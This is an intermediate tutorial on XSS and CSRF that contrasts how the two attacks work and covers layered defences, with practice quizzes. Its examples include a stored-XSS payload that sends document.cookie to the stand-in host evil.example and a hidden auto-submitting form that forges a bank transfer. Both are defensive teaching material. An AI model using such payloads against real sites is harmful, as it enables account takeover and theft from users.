---
summary: Cross-site scripting (XSS) and cross-site request forgery (CSRF) are the two browser attacks interviewers ask about most, and they are constantly confused. You will learn exactly what each attacker can and cannot do, why the defences differ, and how to design layered prevention for a real application.
difficulty: intermediate
minutes: 45
objectives:
  - Explain the difference between XSS and CSRF in terms of where the attacker's code runs and what it can read
  - Trace a stored XSS and a CSRF attack step by step and name the exact point each defence breaks it
  - Choose output encoding, sanitisation, Content Security Policy and Trusted Types for the right XSS cases
  - Design CSRF protection with SameSite cookies, tokens and origin checks, and explain the limits of each
  - Debug common mistakes such as relying on HttpOnly against XSS or on CORS against CSRF
---

## Introduction

A user is logged into their bank at `bank.example`. Their browser holds a session cookie, and every request it sends to `bank.example` carries that cookie automatically. That convenience is what makes the web usable, and it is also what both attacks in this lesson exploit.

In **cross-site scripting (XSS)**, the attacker gets their own JavaScript to run *inside* `bank.example`'s pages. Once their script runs there, the browser treats it exactly like the bank's own code: it can read the page, call the bank's API, and see every response. The attacker has, in effect, become the page.

In **cross-site request forgery (CSRF)**, the attacker never gets code into the bank's pages. Instead, they lure the user to `evil.example`, whose page quietly makes the user's browser *send* a request to `bank.example` — a form submission to transfer money, say. The browser attaches the session cookie, so the bank sees a legitimate-looking request. But the attacker's page cannot read the response, because the same-origin policy keeps it out.

That one difference — **XSS reads and writes as the user; CSRF can only fire blind requests** — explains why the defences are different, why one does not protect against the other, and why interviewers like asking about both together. This lesson teaches each attack, the prevention layers for each, and how to talk about them in an interview.

## Before you start

- **Origins and the same-origin policy** — what counts as the same origin and what the policy blocks. See [[b3-same-origin]] and [[b3-same-site-vs-same-origin]].
- **Cookies** — how the browser decides to attach a cookie, and the `HttpOnly`, `Secure` and `SameSite` attributes. See [[b3-cookie-attributes]] and [[b3-cookie-samesite]].
- **CORS** — what cross-origin resource sharing allows and what it does not stop. See [[b3-cors]].
- Basic HTML forms and `fetch`. See [[b3-fetch]].

## The intuition

Think of the browser as an employee with a company badge (the cookie). Every door in the company building opens when the badge is shown.

**XSS** is like an impostor who gets hired: they sit at the employee's desk, use the badge, open any door, read every document and carry it out. Nothing the company does at the doors helps, because the impostor is on the inside.

**CSRF** is like someone outside the building who sends the employee a convincing note: "Please drop this envelope in the transfer box on floor 3." The employee walks in, badge and all, and drops it. The outsider never sees what happens inside — they only get the action done. The defence is to make the transfer box accept only envelopes stamped with a secret the outsider cannot know, or to make the badge stop working for errands that started outside the company.

The analogy stops working in one place: the browser does not "decide" to obey the attacker. It follows fixed rules — attach cookies by destination, run any script in a page's origin — and the attacks are what those rules allow.

## XSS: the attacker's code runs in your origin

XSS happens when **untrusted data is interpreted as code** by the browser. Your app takes some text — a comment, a search term, a URL fragment — and puts it somewhere the browser parses as HTML or JavaScript, without making sure it stays text. The three classic forms differ only in where the data comes from and where the mistake lives. They are covered individually in [[b3-xss-stored]], [[b3-xss-reflected]] and [[b3-xss-dom-based]].

| Kind | Where the payload lives | Where the bug is | Example |
|---|---|---|---|
| **Stored** | Saved in your database | Server or client renders saved data unsafely | A comment containing a `<script>` tag shown to every visitor |
| **Reflected** | In the request (usually the URL) | Server echoes the input into the response | `/search?q=<script>…` printed back as "Results for …" |
| **DOM-based** | In the URL, `postMessage`, storage | Client JavaScript writes it into a dangerous sink | `el.innerHTML = location.hash.slice(1)` |

Here is a stored XSS in slow motion. A user posts this comment:

```html title="comment.txt"
<img src=x onerror="fetch('//evil.example/?c='+document.cookie)">
```

The server stores it. Later, the page renders comments like this:

```js title="render-comments.js"
for (const c of comments) {
  list.insertAdjacentHTML('beforeend', `<li>${c.text}</li>`); // bug: text parsed as HTML
}
```

Every visitor's browser parses the comment as HTML, creates an `<img>` with a broken `src`, fires `onerror`, and runs the attacker's code in the page's origin. That code is not limited to stealing cookies. Even if the session cookie is `HttpOnly` (unreadable from JavaScript), the script can call `fetch('/api/transfer', { method: 'POST', … })` and the browser attaches the cookie anyway; it can read the response, scrape the page, change the password form, or log keystrokes. **`HttpOnly` limits cookie theft, not XSS.**

### The places where text becomes code

A **sink** is an API or template position where a string is interpreted. The dangerous ones in the browser are:

- HTML parsing: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, and `DOMParser` output that you insert.
- JavaScript execution: `eval`, `new Function`, `setTimeout('string')`, and inline event-handler attributes such as `onerror="…"`.
- URLs that run script: `javascript:` URLs in `href`, `src` or `location`.
- Server templates that print user data into `<script>` blocks, attribute values or HTML without the right escaping for that position.

Each position needs a different kind of escaping. Text inside an HTML element must escape `<` and `&`; a quoted attribute must also escape the quote; data inside a `<script>` block should not be built as a string at all but passed as JSON in a data attribute or a `type="application/json"` script and parsed. This is called **context-aware output encoding**.

## Preventing XSS: layers, not one fix

### Layer 1: keep text as text

The strongest defence is to never put untrusted data into an HTML-parsing sink. Use `textContent` instead of `innerHTML`, `setAttribute` for attributes, and frameworks that escape by default. React, Vue, Angular and Svelte all escape values interpolated into templates (`{comment.text}` in JSX becomes a text node), which removes most XSS from ordinary code.

When you must build HTML strings on a server, escape for the context. A minimal HTML-escaping function shows what "encoding" really does:

```js title="escape.js"
function escapeHtml(s) {
  return s
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
    .replaceAll("'", '&#39;');
}

const comment = '<img src=x onerror="fetch(\'//evil.example/?c=\'+document.cookie)">';
console.log(escapeHtml(comment));
console.log(escapeHtml('Tom & Jerry'));
```

```output
&lt;img src=x onerror=&quot;fetch(&#39;//evil.example/?c=&#39;+document.cookie)&quot;&gt;
Tom &amp; Jerry
```

The browser now shows the comment's characters on screen instead of creating an `<img>` element. `&` is replaced first on purpose: replacing it later would turn the `&` in `&lt;` into `&amp;lt;` and double-escape. This function is safe for element text and quoted attribute values; it is **not** safe inside a `<script>` block, an unquoted attribute, a URL, or CSS, which is why real code uses a template engine that knows the context.

Framework escape hatches reopen the hole: `dangerouslySetInnerHTML` in React, `v-html` in Vue, `[innerHTML]` and `bypassSecurityTrust…` in Angular. URLs are also a gap: escaping does not stop `<a href={userUrl}>` from receiving `javascript:alert(1)`. Validate URLs by parsing them with `new URL()` and allowing only `http:` and `https:` (and `mailto:` if needed).

### Layer 2: sanitise when you really need user HTML

Rich-text editors and Markdown previews need *some* HTML. Escaping would destroy it, so you **sanitise** instead: parse the HTML and keep only an allow-list of tags and attributes (`<b>`, `<a href>` with safe schemes, no `on*` attributes, no `<script>`, no `<iframe>`). Use a maintained library such as DOMPurify rather than regular expressions — HTML parsing has too many edge cases (malformed tags, namespace tricks in SVG and MathML) for a hand-written filter. Sanitise as close to the sink as possible, on the client right before insertion, because that is where the parser that matters lives.

### Layer 3: Content Security Policy

A **Content Security Policy (CSP)** is a response header that tells the browser which scripts may run. A strict policy uses a random **nonce** generated for every response:

```http title="Response header"
Content-Security-Policy: script-src 'nonce-r4nd0m' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```

Only `<script nonce="r4nd0m">` tags run. An injected `<script>` has no valid nonce, inline handlers like `onerror="…"` are blocked, and `'strict-dynamic'` lets trusted scripts load further scripts without listing every domain. CSP does not fix the injection — the attacker's markup still lands in the page and can, for example, inject a fake login form — but it stops the script from executing. It is a **defence in depth** layer for when Layer 1 fails. Design details are in [[b3-csp-nonces-hashes]] and [[b3-interview-csp-design]].

### Layer 4: Trusted Types

**Trusted Types** is a CSP feature (`require-trusted-types-for 'script'`) that makes DOM sinks such as `innerHTML` reject plain strings. Code must pass a `TrustedHTML` object created by a named policy, usually one that runs a sanitiser. This turns every DOM XSS sink in a large codebase into a small number of reviewed policies. It has long been supported in Chromium-based browsers; check current support for other engines before relying on it, and treat it as an addition to, not a replacement for, the layers above.

## CSRF: the attacker borrows your cookies

CSRF works because browsers attach cookies based on **where a request goes**, historically regardless of **which site started it**. A page on `evil.example` can contain:

```html title="evil.example/index.html"
<form action="https://bank.example/transfer" method="POST" id="f">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="5000">
</form>
<script>document.getElementById('f').submit();</script>
```

When the victim opens this page, the browser submits the form to the bank. A form POST is a navigation, and in browsers without `SameSite` protection the bank's session cookie goes with it. The bank checks the cookie, sees a valid session, and moves the money. The attacker never reads the response — they do not need to.

Three facts make CSRF specific:

1. **The attacker needs a state-changing endpoint that trusts cookies alone.** Endpoints that require an `Authorization: Bearer …` header set by JavaScript are not CSRF-able in this way, because a cross-site page cannot make the browser add that header.
2. **CORS does not stop it.** CORS controls whether a script may *read* a cross-origin response. "Simple" requests — `GET`, `HEAD`, or `POST` with a form content type such as `application/x-www-form-urlencoded` — are sent without a preflight, so the side effect has already happened when CORS blocks the read. See [[b3-cors-simple-requests]].
3. **GET must be safe.** If `GET /delete?id=5` deletes something, an `<img src>` tag on any site can trigger it.

A quieter variant is **login CSRF**: the attacker submits *their own* credentials to your login form from their site, so the victim ends up logged into the attacker's account and may save private data there. Login forms need CSRF protection too.

## Preventing CSRF: layered checks on state-changing requests

### SameSite cookies

The `SameSite` cookie attribute tells the browser when to withhold a cookie from requests started by another **site** (registrable domain plus scheme, such as `https://example.com`):

| Value | Cross-site subresource or `fetch` | Cross-site top-level `GET` navigation | Cross-site form `POST` |
|---|---|---|---|
| `Strict` | Not sent | Not sent | Not sent |
| `Lax` | Not sent | Sent | Not sent |
| `None` (requires `Secure`) | Sent | Sent | Sent |

`SameSite=Lax` blocks the form attack above while keeping links from other sites working. Chromium-based browsers treat cookies that have no `SameSite` attribute as `Lax` by default (since Chrome 80 in 2020, with a short exception that still allows top-level cross-site POSTs for two minutes after a cookie is set). Not every browser applies that default, so **set `SameSite` explicitly**.

`SameSite` has two important limits. First, it is about *sites*, not *origins*: `evil.example.com` and `bank.example.com` are the same site, so a compromised or user-controlled subdomain can still forge requests. Second, `Lax` still sends cookies on top-level `GET` navigations, which is another reason `GET` must never change state. Details are in [[b3-csrf-samesite-defense]].

### Anti-CSRF tokens

The classic defence is a **synchronizer token**: the server generates a random secret per session, embeds it in its own pages (a hidden form field or a meta tag that JavaScript copies into a header), and rejects state-changing requests that do not include it. The attacker's page cannot read your pages (same-origin policy), so it cannot learn the token. See [[b3-csrf-tokens]].

```js title="csrf-token.js"
const sessions = new Map();

function newToken() {
  const bytes = crypto.getRandomValues(new Uint8Array(32));
  return Array.from(bytes, (b) => b.toString(16).padStart(2, '0')).join('');
}

// Constant-time comparison: always looks at every character
function safeEqual(a, b) {
  if (a.length !== b.length) return false;
  let diff = 0;
  for (let i = 0; i < a.length; i++) diff |= a.charCodeAt(i) ^ b.charCodeAt(i);
  return diff === 0;
}

function login(sessionId) {
  const csrfToken = newToken();
  sessions.set(sessionId, { csrfToken });
  return csrfToken;
}

function checkCsrf(sessionId, sentToken) {
  const expected = sessions.get(sessionId)?.csrfToken;
  if (!expected || typeof sentToken !== 'string') return false;
  return safeEqual(expected, sentToken);
}

const token = login('s1');
console.log('own form sends token:', checkCsrf('s1', token));
console.log('forged form, no token:', checkCsrf('s1', undefined));
console.log('forged form, guess:', checkCsrf('s1', 'guess'));
console.log('token length:', token.length);
```

```output
own form sends token: true
forged form, no token: false
forged form, guess: false
token length: 64
```

The token is 32 bytes from a cryptographically secure generator, written as 64 hex characters, so guessing is not practical. The constant-time comparison avoids leaking how many leading characters matched through response timing. In a real server the token is tied to the session, sent back by your own forms or by a fetch wrapper in a header such as `X-CSRF-Token`, and checked by middleware on every `POST`, `PUT`, `PATCH` and `DELETE`.

The **double-submit cookie** pattern avoids server-side storage: the server sets a random value in a cookie, and the client copies it into a header; the server checks they match. A plain double-submit cookie can be defeated by an attacker who can *write* cookies for your domain (for example from a sibling subdomain), so the recommended form is a **signed** double-submit token bound to the session with an HMAC. See [[b3-csrf-double-submit]].

### Origin and Fetch Metadata checks

Browsers send headers the attacker's page cannot forge. `Origin` names the origin that started a `POST`, and the **Fetch Metadata** header `Sec-Fetch-Site` says whether the request is `same-origin`, `same-site`, `cross-site` or `none` (user typed the URL). A server can reject state-changing requests whose `Sec-Fetch-Site` is `cross-site`, or whose `Origin` is not on an allow-list. This is cheap, works for APIs, and pairs well with `SameSite`. Allow for older clients or proxies that omit the headers by falling back to a token check, not by allowing the request.

### Custom headers for JSON APIs

If your API accepts only `Content-Type: application/json` or requires a custom header, a cross-site page cannot send that request without a CORS preflight, and your server's CORS policy will refuse the preflight. This is real protection only if the server **rejects** requests without the header or with a form content type; many frameworks happily parse a form body too.

## How the two attacks interact

XSS beats every CSRF defence. Script running in your origin can read the CSRF token from the page, its requests are same-origin so `SameSite` does not apply, and `Origin` will be your own. So CSRF protection assumes you have no XSS. The reverse is not true: CSRF defences do nothing for XSS.

```mermaid title="What the attacker controls in each attack"
flowchart LR
  A["XSS: attacker script runs in bank.example"] --> B["Sends requests with cookies"]
  A --> C["Reads responses and page"]
  D["CSRF: page on evil.example"] --> E["Browser sends request with cookies"]
  D -.->|"blocked by same-origin policy"| F["Read response"]
```

| | XSS | CSRF |
|---|---|---|
| Attacker code runs in | Your origin | Their own site |
| Can read responses | Yes | No |
| Needs | An injection bug | A cookie-authenticated state-changing endpoint |
| Main defences | Output encoding, sanitisation, CSP, Trusted Types | `SameSite`, tokens, `Origin` / `Sec-Fetch-Site` checks |
| `HttpOnly` helps? | Only against cookie theft | No |
| CORS helps? | No | No for simple requests |

## In real systems

A typical production setup combines the layers. Session cookies are `HttpOnly; Secure; SameSite=Lax` (or `Strict` for admin tools), and the `__Host-` prefix pins them to one host. A framework such as Django, Rails, Laravel or Spring Security issues and checks CSRF tokens automatically for form posts, and single-page apps read the token from a cookie or meta tag and send it in a header through one `fetch` wrapper. The frontend uses a framework that escapes by default, bans `dangerouslySetInnerHTML` outside a reviewed component that runs DOMPurify, and validates user-supplied URLs. A nonce-based CSP is first deployed with `Content-Security-Policy-Report-Only` to collect violations, then enforced. Large sites add Trusted Types so new DOM sinks fail in code review rather than in production.

## Common mistakes

- **"Our cookies are `HttpOnly`, so XSS is fine."** The script cannot read the cookie but can still send authenticated requests and read the responses. Fix the injection; `HttpOnly` only shrinks the damage.
- **"We have CORS, so no CSRF."** CORS blocks reading responses, not sending simple requests. The transfer already happened.
- **Escaping for the wrong context.** HTML-escaping a value and then placing it in a `<script>` block, an unquoted attribute, or a `href` still allows XSS. Pass data as JSON and validate URL schemes.
- **Sanitising with a regex.** Stripping `<script>` misses `<img onerror>`, `<svg onload>` and many parser quirks. Use a maintained sanitiser.
- **State changes on `GET`.** `SameSite=Lax` sends cookies on cross-site top-level `GET` navigations, and images can trigger `GET` anywhere.
- **Relying on the browser's default `SameSite`.** Set it explicitly; the Lax default is not universal.
- **Forgetting login and logout forms.** Login CSRF lets an attacker sign the victim into the attacker's account.
- **Storing tokens in `localStorage` and calling it CSRF-proof.** Bearer tokens in a header do avoid CSRF, but any XSS can read `localStorage` and exfiltrate the token for use elsewhere, which is worse than riding a session.

## Interview perspective

**"What is the difference between XSS and CSRF?"** Lead with where the code runs and what it can read: XSS runs attacker script in your origin and can read everything; CSRF makes the victim's browser send a request from another site and cannot read the response. Then map defences to that difference.

**"How would you prevent XSS in a React app?"** Rely on JSX escaping; ban or wrap `dangerouslySetInnerHTML` with a sanitiser; validate URL schemes for `href` and `src`; avoid `eval`-like APIs; add a nonce-based CSP with `strict-dynamic`; consider Trusted Types; keep session cookies `HttpOnly`.

**"Is `SameSite=Lax` enough against CSRF?"** Good answer: it blocks most cross-site POSTs, but it does not cover same-site attackers on sibling subdomains, it allows top-level GETs, and older or non-default browser behaviour varies. So add a token or `Origin`/`Sec-Fetch-Site` check for state-changing requests.

**Follow-up: "Why does XSS defeat CSRF tokens?"** Same-origin script can read the token from the DOM and send same-site requests with the right `Origin`.

> [!INTERVIEW] A one-sentence summary that lands well
> "XSS is a failure to keep data from becoming code in my origin; CSRF is a failure to check that a cookie-authenticated request was intended by my own pages — so I prevent XSS at every sink and with CSP, and CSRF with SameSite cookies plus a token or origin check."

## Practice

1. A search page prints `Results for <q>` using a server template that HTML-escapes `q`. The same value is also placed in `<script>var q = "<q>";</script>`. Explain why the second use is still exploitable and how to fix it.
2. Your API uses cookies and accepts `POST /api/settings` with JSON. A colleague says CSRF is impossible because the body is JSON. Under what server behaviour is that false?
3. Design the cookie attributes and CSRF strategy for an app served at `app.example.com` with a marketing site at `www.example.com` that runs third-party scripts.

```quiz
Q: A site's session cookie is `HttpOnly; Secure; SameSite=Strict`. An attacker finds a stored XSS bug. What can their script do?
- [ ] Nothing, because `HttpOnly` hides the cookie from JavaScript
- [ ] Only read the page, because `SameSite=Strict` blocks requests
- [x] Send authenticated requests to the site and read the responses
- [ ] Only steal the cookie through `document.cookie`
> The script runs in the site's own origin, so its requests are same-site and the browser attaches the cookie. `HttpOnly` only stops it from reading the cookie value; `SameSite` only affects requests started by other sites.
```

```quiz
Q: Why does a correctly configured CORS policy not stop a CSRF attack that uses a hidden HTML form?
- [ ] Browsers ignore CORS for HTTPS sites
- [x] A form POST is a simple request that is sent without a preflight; CORS only controls reading the response
- [ ] Forms bypass the same-origin policy entirely, including reading responses
- [ ] CORS only applies to `GET` requests
> CORS is a read permission. Simple requests reach the server and cause side effects before any CORS check matters; the attacker does not need to read the response. Forms do not let the attacker read the response either.
```

```quiz
Q: Which situation does `SameSite=Lax` NOT protect against?
- [ ] A hidden form on `evil.example` posting to `bank.example`
- [ ] An `<img>` on `evil.example` loading `bank.example/api/data`
- [x] A form on `forum.bank.example` (user-controlled content) posting to `app.bank.example`
- [ ] A `fetch` from `evil.example` with `credentials: 'include'`
> `SameSite` compares sites, and both subdomains belong to the site `bank.example`, so the cookie is sent. Add a token or an `Origin` check to cover same-site attackers.
```

## Quick revision {#quick-revision}

- **XSS**: untrusted data interpreted as code in your origin. Stored, reflected, DOM-based. Attacker can send *and read* as the user.
- **CSRF**: another site makes the browser send a cookie-authenticated request. Attacker cannot read the response.
- XSS sinks: `innerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, inline handlers, `javascript:` URLs, unsafe template positions.
- XSS layers: keep text as text (`textContent`, framework escaping) → context-aware encoding → sanitise user HTML with DOMPurify → nonce CSP with `strict-dynamic` → Trusted Types.
- CSRF layers: `SameSite=Lax/Strict` set explicitly → synchronizer or signed double-submit token → `Origin` / `Sec-Fetch-Site` checks → safe `GET`.
- `HttpOnly` stops cookie reads, not XSS. CORS stops reads, not simple requests. `SameSite` is per site, not origin.
- XSS defeats CSRF defences; CSRF defences do nothing for XSS.

## Key takeaways {#key-takeaways}

- The core difference: XSS puts attacker code inside your origin; CSRF only borrows the browser's automatic cookies from outside.
- Prevent XSS where data meets a sink: escape by context, sanitise when HTML is required, and validate URL schemes.
- CSP and Trusted Types are safety nets that limit damage when an injection slips through.
- Prevent CSRF by making cookies stay home (`SameSite`) and by requiring proof of intent (tokens or origin checks) on every state-changing request.
- Never let `GET` change state, and protect login forms as well.
- Fixing XSS comes first, because XSS defeats every CSRF control.
